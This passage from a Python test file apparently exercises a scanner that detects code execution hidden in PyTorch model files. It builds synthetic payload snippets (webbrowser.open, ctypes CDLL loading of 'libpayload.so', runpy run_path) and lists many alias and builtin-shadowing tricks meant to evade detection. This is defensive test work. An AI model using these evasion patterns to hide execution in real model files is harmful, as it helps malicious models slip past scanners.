            for index in range(jit_script_module._MAX_PRIORITY_ASSIGNMENT_PROBES)
        )
        captures = b"".join(f"value_{index} = wb.open\n".encode() for index in range(1_000))
        source = (
            b"\x00\xffimport webbrowser as wb\n"
            + padding
            + state
            + captures
            + b"value_999('https://example.invalid')\n"
            + padding
        )
        normalized_state_bytes = 0
        real_sub = jit_script_module.re.sub

        def counting_sub(pattern: Any, replacement: Any, string: Any, *args: Any, **kwargs: Any) -> Any:
            nonlocal normalized_state_bytes
            if pattern == rb"\s+" and b"wb.open = wb.open" in string:
                normalized_state_bytes += len(string)
            return real_sub(pattern, replacement, string, *args, **kwargs)

        monkeypatch.setattr(jit_script_module.re, "sub", counting_sub)

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "Web browser launch detected"
            for finding in findings
        )
        assert normalized_state_bytes < len(state) * 20

    def test_scan_model_bounds_nonpriority_late_continuation_expansion(self, monkeypatch: pytest.MonkeyPatch) -> None:
        detector = JITScriptDetector()
        padding = _priority_snippet_padding()
        continuation = (b"x + \\\n" * 1_000) + b"0\n"
        source = (
            b"\x00\xffimport webbrowser as wb\n"
            + padding
            + continuation
            + b"opener = wb.open\nopener('https://example.invalid')\n"
            + padding
        )
        bounded_statement_calls = 0
        real_bounded_statement = jit_script_module._bounded_late_binding_statement

        def counting_bounded_statement(
            candidate: bytes, line_start: int, line_end: int
        ) -> tuple[bytes, tuple[int, int]]:
            nonlocal bounded_statement_calls
            bounded_statement_calls += 1
            return real_bounded_statement(candidate, line_start, line_end)

        monkeypatch.setattr(jit_script_module, "_bounded_late_binding_statement", counting_bounded_statement)

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "Web browser launch detected"
            for finding in findings
        )
        assert bounded_statement_calls < 20

    def test_scan_model_bounds_typed_member_handler_exception_resolution(self, monkeypatch: pytest.MonkeyPatch) -> None:
        detector = JITScriptDetector()
        padding = _priority_snippet_padding()
        handler = b"try:\n    raise RuntimeError()\nexcept RuntimeError:\n    c.CDLL = print\n"
        # Keep enough handlers across a full snippet to exhaust the real source-start budget.
        block = handler.ljust(255, b"#") + b"\n"
        handlers = block * (jit_script_module._MAX_EMBEDDED_PYTHON_SOURCE_START_PROBES + 1)
        source = b"\x00\xffimport ctypes as c\n" + padding + handlers + b"loader = c.CDLL\nloader('safe')\n" + padding
        prefix_resolution_calls = 0
        real_resolver = jit_script_module._resolved_exception_name_before

        def counting_resolver(candidate: bytes, offset: int, exception_name: str) -> str | None:
            nonlocal prefix_resolution_calls
            prefix_resolution_calls += 1
            return real_resolver(candidate, offset, exception_name)

        monkeypatch.setattr(jit_script_module, "_resolved_exception_name_before", counting_resolver)

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert any(finding.type == "analysis_incomplete" and "source-start" in finding.message for finding in findings)
        assert prefix_resolution_calls < 2

    @pytest.mark.parametrize(
        ("prefix", "initial_binding", "endpoint", "expected_pattern"),
        [
            (
                b"import webbrowser as wb\n",
                b"value_0 = wb.open\n",
                b"value_1999('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"import ctypes as c\n",
                b"value_0 = c.CDLL\n",
                b"value_1999('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"import ctypes as c\n",
                b"value_0 = c.cdll\n",
                b"value_1999.msvcrt\n",
                "Native library loading detected",
            ),
            (
                b"from webbrowser import open as value_0\n",
                b"",
                b"value_1999('https://example.invalid')\n",
                "Web browser launch detected",
            ),
            (
                b"from ctypes import CDLL as value_0\n",
                b"",
                b"value_1999('libpayload.so')\n",
                "Native library loading detected",
            ),
            (
                b"from ctypes import cdll as value_0\n",
                b"",
                b"value_1999.msvcrt\n",
                "Native library loading detected",
            ),
        ],
    )
    def test_scan_model_preserves_late_rule_identity_beyond_replay_budget(
        self, detector: JITScriptDetector, prefix: bytes, initial_binding: bytes, endpoint: bytes, expected_pattern: str
    ) -> None:
        padding = _priority_snippet_padding()
        bindings = initial_binding + b"".join(
            f"value_{index} = value_{index - 1}\n".encode() for index in range(1, 2_000)
        )
        source = b"\x00\xff" + prefix + padding + bindings + endpoint + padding

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == expected_pattern for finding in findings
        )
        assert not any(
            finding.type == "code_execution_pattern"
            and finding.pattern == "Dynamic module execution detected"
            and expected_pattern != "Dynamic module execution detected"
            for finding in findings
        )

    def test_scan_model_bounds_typed_proof_inference_for_repeated_late_member_bindings(
        self, detector: JITScriptDetector, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        padding = _priority_snippet_padding()
        bindings = b"".join(
            (f"wb.open = wb{' ' * (index + 1)}.open\nvalue_{index} = wb{' ' * (index + 1)}.open\n").encode()
            for index in range(500)
        )
        source = (
            b"\x00\xffimport webbrowser as wb\n"
            + padding
            + bindings
            + b"value_499('https://example.invalid')\n"
            + padding
        )
        resolver_calls = 0
        real_resolver = jit_script_module._resolve_alias_aware_high_risk_calls

        def counting_resolver(tree: ast.AST) -> set[tuple[str, str]]:
            nonlocal resolver_calls
            resolver_calls += 1
            return real_resolver(tree)

        monkeypatch.setattr(jit_script_module, "_resolve_alias_aware_high_risk_calls", counting_resolver)

        findings = detector.scan_model(source, "pytorch", "payload.bin")

        assert any(
            finding.type == "code_execution_pattern" and finding.pattern == "Web browser launch detected"
            for finding in findings
        )
        assert resolver_calls <= jit_script_module._MAX_PRIORITY_ASSIGNMENT_PROBES + 10

    @pytest.mark.parametrize("shadow", [b"class runner:\n    pass\n", b"del runner\n"])
    def test_scan_model_preserves_definite_late_alias_shadow(self, shadow: bytes) -> None:
        source = _padded_source(b"\x00\xfffrom runpy import run_path as runner\n", shadow + b"(runner)('safe')\n")

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    def test_scan_model_preserves_forwarded_late_class_shadow(self) -> None:
        source = _padded_source(
            b"\x00\xffimport runpy as rp\n",
            b"runner = rp.run_path\nclass runner:\n    pass\nforward = runner\n(forward)('safe')\n",
        )

        assert "Dynamic module execution detected" not in _execution_patterns(source)

    @pytest.mark.parametrize(
        ("prefix_state", "late_state", "expect_finding"),
        [
            (b"", b"rp.run_path = print\n" + b"rp.run_module = print\n" * 8, False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"rp.run_path: object = original\n" + b"rp.run_module = print\n" * 8,
                True,
            ),
            *[
                (b"", mutation, False)
                for mutation in (
                    b"del rp.run_path\n",
                    b"rp.__dict__['run_path'] = print\n",
                    b"vars(rp).update(run_path=print)\n",
                    b"rp.__dict__.update({'other': print, 'run_path': print})\n",
                    b"vars(rp).update(other=print, run_path=print)\n",
                    b"rp.__dict__.update(**{'run_path': print})\n",
                    b"dict.update(rp.__dict__, run_path=print)\n",
                    b"overwrite = dict.update\noverwrite(rp.__dict__, run_path=print)\n",
                    b"import builtins\noverwrite = builtins.dict.update\noverwrite(rp.__dict__, run_path=print)\n",
                    b"import builtins as bi\nbi.dict.update(rp.__dict__, run_path=print)\n",
                    b"ns = rp.__dict__\nns.update(run_path=print)\n",
                    b"restore = vars(rp).update\nrestore(run_path=print)\n",
                    b"import builtins\nnamespace_of = builtins.vars\nbuiltins.vars = lambda obj: {}\n"
                    b"mapping = namespace_of(rp)\nrestore = mapping.update\nrestore(run_path=print)\n",
                    b"\x00\xffns = rp.__dict__\nns.update(run_path=print)\n",
                    b"\x00\xffrestore = vars(rp).update\nrestore(run_path=print)\n",
                    b"mod = rp\nns = mod.__dict__\nns.update(run_path=print)\n",
                    b"mod = rp\nrestore = vars(mod).update\nrestore(run_path=print)\n",
                    b"mod = rp\nmapping = mod.__dict__\nrestore = mapping.update\nrestore(run_path=print)\n",
                    b"mod = rp\nmapping = mod.__dict__\nsecond = mapping\nrestore = second.update\n"
                    b"restore(run_path=print)\n",
                    b"mod = rp\nmapping = mod.__dict__\nrestore = mapping.update\napply = restore\n"
                    b"apply(run_path=print)\n",
                    b"rp.__dict__['run' + '_path'] = print\n",
                    b"rp.__dict__[\n    'run' + '_path'\n] = print\n",
                )
            ],
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"class Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
                b"dict = Safe\ndict.update(rp.__dict__, run_path=original)\n",
                False,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins as bi\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nbi.dict = Safe\nbuiltins.dict.update(rp.__dict__, run_path=original)\n",
                False,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"class Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
                b"real_dict = dict\ndict = Safe\ndict = real_dict\n"
                b"dict.update(rp.__dict__, run_path=original)\n",
                True,
            ),
            (
                b"",
                b"class Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
                b"real_dict = dict\ndict = Safe\ndict = real_dict\n"
                b"dict.update(rp.__dict__, run_path=print)\n",
                False,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins as bi\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nreal_dict = bi.dict\nbi.dict = Safe\nbi.dict = real_dict\n"
                b"builtins.dict.update(rp.__dict__, run_path=original)\n",
                True,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins as bi\nbi.dict.update(rp.__dict__, run_path=original)\n",
                True,
            ),
            (
                b"",
                b"class Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
                b"if globals().get('enabled'):\n    dict = Safe\n"
                b"dict.update(rp.__dict__, run_path=print)\n",
                True,
            ),
            (
                b"",
                b"rp.run_path = print\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nif globals().get('enabled'):\n    dict = Safe\n"
                b"dict.update(rp.__dict__, run_path=print)\n",
                False,
            ),
            (
                b"",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nif globals().get('enabled'):\n    builtins.dict = Safe\n"
                b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                True,
            ),
            (
                b"",
                b"rp.run_path = print\nimport builtins\nclass Safe:\n    @staticmethod\n"
                b"    def update(*args, **kwargs):\n        pass\nif globals().get('enabled'):\n"
                b"    builtins.dict = Safe\nbuiltins.dict.update(rp.__dict__, run_path=print)\n",
                False,
            ),
            *[
                (b"", mutation, True)
                for mutation in (
                    b"class Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n        pass\n"
                    b"if globals().get('enabled'):\n    dict = Safe\n"
                    b"dict.update(\n    rp.__dict__, run_path=print\n)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nbuiltins.__dict__['dict'] = Safe\n"
                    b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nbuiltins.__dict__.update(dict=Safe)\n"
                    b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                )
            ],
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\nmapping = builtins.__dict__\n"
                b"mapping.update(dict=real)\nbuiltins.dict.update(rp.__dict__, run_path=original)\n",
                True,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\nbuiltins.__dict__.update(\n"
                b"    dict=real\n)\nbuiltins.dict.update(rp.__dict__, run_path=original)\n",
                True,
            ),
            (
                b"",
                b"import builtins\ngetattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                False,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins\ngetattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                True,
            ),
            (
                b"",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\ndef inert():\n    builtins.dict = Safe\n"
                b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                False,
            ),
            (
                b"",
                b"import builtins as bi\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nvars(bi).update(dict=Safe)\n"
                b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                True,
            ),
            (
                b"",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nbi = builtins\nbi.dict = Safe\n"
                b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                True,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins as bi\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nclass Holder:\n    pass\nbi = Holder()\nbi.dict = Safe\n"
                b"builtins.dict.update(rp.__dict__, run_path=original)\n",
                True,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"class Restore:\n    rp.run_path = original\n",
                True,
            ),
            (b"", b"class SafeState:\n    rp.run_path = print\n", False),
            (
                b"",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nclass Shadow:\n    builtins.dict = Safe\n"
                b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                True,
            ),
            (
                b"",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\ngetattr = lambda *args: Safe\n"
                b"getattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                True,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\ngetattr = lambda *args: Safe\n"
                b"getattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                False,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nvars = lambda obj: {}\nvars(builtins).update(dict=Safe)\n"
                b"builtins.dict.update(rp.__dict__, run_path=original)\n",
                True,
            ),
            *[
                (b"", mutation, False)
                for mutation in (
                    b"restore = (\n    dict.update\n)\nrestore(rp.__dict__, run_path=print)\n",
                    b"import builtins\nrestore = getattr(builtins, 'dict').update\n"
                    b"restore(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\nmapping = builtins.__dict__\n"
                    b"restore = mapping.update\nrestore(dict=real)\n"
                    b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                )
            ],
            (
                b"",
                b"ns = rp.__dict__\nif globals().get('enabled'):\n    ns = {}\nns.update(run_path=print)\n",
                True,
            ),
            (
                b"",
                b"class Safe:\n    run_path = print\nmod = rp\n"
                b"if globals().get('enabled'):\n    mod = Safe\nmod.run_path = print\n",
                True,
            ),
            (
                b"",
                b"class SafeState:\n    apply = dict.update\n    apply(rp.__dict__, run_path=print)\n",
                False,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\ngetattr = lambda *args: Safe\n"
                b"if globals().get('enabled'):\n    getattr = builtins.getattr\n"
                b"getattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                True,
            ),
            *[
                (b"", mutation, True)
                for mutation in (
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nbuiltins.getattr = lambda *args: Safe\n"
                    b"builtins.getattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nbuiltins.getattr = lambda *args: Safe\n"
                    b"getattr \\\n (builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nif globals().get('enabled'):\n    builtins.getattr = lambda *args: Safe\n"
                    b"getattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nbuiltins.__dict__['getattr'] = lambda *args: Safe\n"
                    b"getattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nvars(builtins)['getattr'] = lambda *args: Safe\n"
                    b"builtins.getattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nvars(builtins).__setitem__('getattr', lambda *args: Safe)\n"
                    b"builtins.getattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nvars(builtins).update(getattr=lambda *args: Safe)\n"
                    b"builtins.getattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\nbuiltins.vars = lambda obj: {}\n"
                    b"vars(builtins).update(dict=real)\n"
                    b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                )
            ],
            *[
                (b"original = rp.run_path\nrp.run_path = print\n", mutation, True)
                for mutation in (
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal_getattr = builtins.getattr\nbuiltins.getattr = lambda *args: Safe\n"
                    b"builtins.getattr = real_getattr\n"
                    b"builtins.getattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal_getattr = builtins.getattr\nbuiltins.getattr = lambda *args: Safe\n"
                    b"real_getattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal_getattr = builtins.getattr\nbuiltins.getattr = lambda *args: Safe\n"
                    b"if globals().get('enabled'):\n    builtins.getattr = real_getattr\n"
                    b"builtins.getattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal_getattr = builtins.getattr\nbuiltins.getattr = lambda *args: Safe\n"
                    b"enabled = True\nif globals().get('enabled'):\n    real_getattr = lambda *args: Safe\n"
                    b"builtins.getattr = real_getattr\n"
                    b"builtins.getattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal_getattr = builtins.getattr\nenabled = True\n"
                    b"if globals().get('enabled'):\n    real_getattr = lambda *args: Safe\n"
                    b"real_getattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                )
            ],
            (
                b"",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nreal_dict = builtins.dict\nbuiltins.dict = Safe\n"
                b"real_vars = builtins.vars\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n"
                b"real_vars(builtins).update(dict=real_dict)\n"
                b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                True,
            ),
            (
                b"",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nreal_dict = builtins.dict\nbuiltins.dict = Safe\n"
                b"real_vars = builtins.vars\nenabled = True\n"
                b"if globals().get('enabled'):\n    real_vars = lambda obj: {}\n"
                b"namespace = real_vars(builtins)\nnamespace.update(dict=real_dict)\n"
                b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                True,
            ),
            *[
                (b"original = rp.run_path\nrp.run_path = print\n", mutation, True)
                for mutation in (
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\n"
                    b"mapping = builtins.__dict__\nput = mapping.__setitem__\nput('dict', real)\n"
                    b"builtins.dict.update(rp.__dict__, run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\n"
                    b"real.__setitem__(builtins.__dict__, 'dict', real)\n"
                    b"builtins.dict.update(rp.__dict__, run_path=original)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nreal = builtins.dict\nbuiltins.dict = Safe\nput = real.__setitem__\n"
                    b"put(builtins.__dict__, 'dict', real)\n"
                    b"builtins.dict.update(rp.__dict__, run_path=original)\n",
                    b"setattr(rp, 'run_path', original)\n",
                    b"import builtins\nrestore = builtins.setattr\nrestore(rp, 'run_path', original)\n",
                    b"dict.__setitem__(rp.__dict__, 'run_path', original)\n",
                    b"put = dict.__setitem__\nput(rp.__dict__, 'run_path', original)\n",
                    b"import builtins\nnamespace = builtins.vars(rp)\nput = namespace.__setitem__\n"
                    b"put('run_path', original)\n",
                    b"import builtins\nnamespace = builtins.vars(rp)\nput = namespace.__setitem__\n"
                    b"relay = put\nrelay('run_path', original)\n",
                )
            ],
            (b"", b"put = dict.__setitem__\nput(rp.__dict__, 'run_path', print)\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"mapping = rp.__dict__\nmapping |= {'run_path': original}\n",
                True,
            ),
            (b"", b"mapping = rp.__dict__\nmapping |= {'run_path': print}\n", False),
            (b"", b"mapping = rp.__dict__\nmapping['run_path'] = print\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"mapping = rp.__dict__\nmapping['run_path'] = original\n",
                True,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"rp.__dict__.update([('run_path', original)])\n",
                True,
            ),
            (b"", b"rp.__dict__.update([('run_path', print)])\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"mapping = rp.__dict__\nrestore = mapping.update\nrestore([('run_path', original)])\n",
                True,
            ),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"rp.__dict__.__ior__({'run_path': original})\n",
                True,
            ),
            (b"", b"rp.__dict__.__ior__({'run_path': print})\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"dict.__ior__(rp.__dict__, {'run_path': original})\n",
                True,
            ),
            (b"", b"dict.__ior__(rp.__dict__, {'run_path': print})\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"del rp.run_path\nrp.__dict__.setdefault('run_path', original)\n",
                True,
            ),
            (b"", b"del rp.run_path\nrp.__dict__.setdefault('run_path', print)\n", False),
            *[
                (b"original = rp.run_path\nrp.run_path = print\n", mutation, True)
                for mutation in (
                    b"del rp.run_path\ndict.setdefault(rp.__dict__, 'run_path', original)\n",
                    b"del rp.run_path\nput = rp.__dict__.setdefault\nput('run_path', original)\n",
                    b"del rp.__dict__['run_path']\nrp.__dict__.setdefault('run_path', original)\n",
                )
            ],
            (b"", b"del rp.__dict__['run_path']\nrp.__dict__.setdefault('run_path', print)\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"rp.__dict__.pop('run_path')\nrp.__dict__.setdefault('run_path', original)\n",
                True,
            ),
            (b"", b"rp.__dict__.pop('run_path')\nrp.__dict__.setdefault('run_path', print)\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"del rp.run_path\nput = dict.setdefault\nput(rp.__dict__, 'run_path', original)\n",
                True,
            ),
            (b"", b"del rp.run_path\nput = dict.setdefault\nput(rp.__dict__, 'run_path', print)\n", False),
            *[
                (b"original = rp.run_path\nrp.run_path = print\n", mutation, True)
                for mutation in (
                    b"del rp.run_path; rp.__dict__.setdefault('run_path', original)\n",
                    b"(rp.__dict__.pop('run_path'), rp.__dict__.setdefault('run_path', original))\n",
                    b"dict.pop(rp.__dict__, 'run_path')\nrp.__dict__.setdefault('run_path', original)\n",
                    b"dict.__delitem__(rp.__dict__, 'run_path')\nrp.__dict__.setdefault('run_path', original)\n",
                    b"remove = rp.__dict__.pop\nremove('run_path')\nrp.__dict__.setdefault('run_path', original)\n",
                    b"remove = dict.pop\nremove(rp.__dict__, 'run_path')\n"
                    b"rp.__dict__.setdefault('run_path', original)\n",
                    b"remove = dict.__delitem__\nremove(rp.__dict__, 'run_path')\n"
                    b"rp.__dict__.setdefault('run_path', original)\n",
                    b"delattr(rp, 'run_path')\nrp.__dict__.setdefault('run_path', original)\n",
                )
            ],
            (b"", b"dict.pop(rp.__dict__, 'run_path')\nrp.__dict__.setdefault('run_path', print)\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"del rp.run_path\nrp.__dict__.setdefault('run_path', original)\n"
                b"runner = rp.run_path\nrunner('payload.py')\nrp.run_path = print\n",
                True,
            ),
            (
                b"",
                b"rp.run_path = print\nrp.__dict__.setdefault('run_path', original)\n",
                False,
            ),
            *[
                (b"", mutation, True)
                for mutation in (
                    b"import builtins\nnamespace_of = builtins.vars\nenabled = True\n"
                    b"if globals().get('enabled'):\n    namespace_of = lambda obj: {}\n"
                    b"mapping = namespace_of(rp)\nmapping.update(run_path=print)\n",
                    b"import builtins\nnamespace_of = builtins.vars\nenabled = True\n"
                    b"if globals().get('enabled'):\n    namespace_of = lambda obj: {}\n"
                    b"mapping = namespace_of(rp)\nrestore = mapping.update\nrestore(run_path=print)\n",
                    b"import builtins\nnamespace_of = builtins.vars\nenabled = True\n"
                    b"if globals().get('enabled'):\n    namespace_of = lambda obj: {}\n"
                    b"mapping = namespace_of(rp)\nsecond = mapping\nsecond.update(run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nread_descriptor = builtins.getattr\nenabled = True\n"
                    b"if globals().get('enabled'):\n    read_descriptor = lambda *args: Safe\n"
                    b"restore = read_descriptor(builtins, 'dict').update\n"
                    b"restore(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nread_descriptor = builtins.getattr\nenabled = True\n"
                    b"if globals().get('enabled'):\n    read_descriptor = lambda *args: Safe\n"
                    b"restore = read_descriptor(builtins, 'dict').update\napply = restore\n"
                    b"apply(rp.__dict__, run_path=print)\n",
                    b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                    b"        pass\nbuiltins.getattr = lambda *args: Safe\nbuiltins.getattr = getattr\n"
                    b"builtins.getattr(builtins, 'dict').update(rp.__dict__, run_path=print)\n",
                )
            ],
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\ngetattr = lambda *args: Safe\ndel getattr\n"
                b"getattr(builtins, 'dict').update(rp.__dict__, run_path=original)\n",
                True,
            ),
            (
                b"",
                b"import builtins\nclass Safe:\n    @staticmethod\n    def update(*args, **kwargs):\n"
                b"        pass\nvars = lambda obj: {}\ndel vars\nvars(builtins).update(dict=Safe)\n"
                b"builtins.dict.update(rp.__dict__, run_path=print)\n",
                True,
            ),
            (b"", b"if False:\n    dict = object\ndict.update(rp.__dict__, run_path=print)\n", False),
            (
                b"original = rp.run_path\nrp.run_path = print\n",
                b"if False:\n    dict = object\ndict.update(rp.__dict__, run_path=original)\n",
                True,
            ),
            *[
                (prefix, b"rp.__dict__.setdefault('run_path', original)\n", True)
                for prefix in (
                    b"original = rp.run_path\nrp.run_path = print\ndict.pop(rp.__dict__, 'run_path')\n",
                    b"original = rp.run_path\nrp.run_path = print\nremove = dict.pop\n"
                    b"remove(rp.__dict__, 'run_path')\n",
                    b"import builtins\noriginal = rp.run_path\nrp.run_path = print\nremove = builtins.dict.pop\n"
                    b"remove(rp.__dict__, 'run_path')\n",
                    b"import builtins as bi\noriginal = rp.run_path\nrp.run_path = print\n"
                    b"bi.dict.pop(rp.__dict__, 'run_path')\n",
                    b"import builtins\noriginal = rp.run_path\nrp.run_path = print\n"
                    b"real_dict = builtins.dict\nreal_dict.pop(rp.__dict__, 'run_path')\n",
                    b"import builtins\noriginal = rp.run_path\nrp.run_path = print\n"
                    b"real_dict = builtins.dict\nremove = real_dict.pop\nremove(rp.__dict__, 'run_path')\n",
                    b"from builtins import dict as real_dict\noriginal = rp.run_path\nrp.run_path = print\n"
                    b"real_dict.pop(rp.__dict__, 'run_path')\n",
                    b"from builtins import (\n    dict as real_dict,\n)\n"
                    b"original = rp.run_path\nrp.run_path = print\nreal_dict.pop(rp.__dict__, 'run_path')\n",
                    b"from builtins import (\n    dict as real_dict,\n    len as spare,\n)\n"
                    b"original = rp.run_path\nrp.run_path = print\nreal_dict.pop(rp.__dict__, 'run_path')\n",
                    b"pass; from builtins import dict as real_dict\n"
                    b"original = rp.run_path\nrp.run_path = print\nreal_dict.pop(rp.__dict__, 'run_path')\n",
                    b"0; from builtins import dict as real_dict\n"
                    b"original = rp.run_path\nrp.run_path = print\nreal_dict.pop(rp.__dict__, 'run_path')\n",
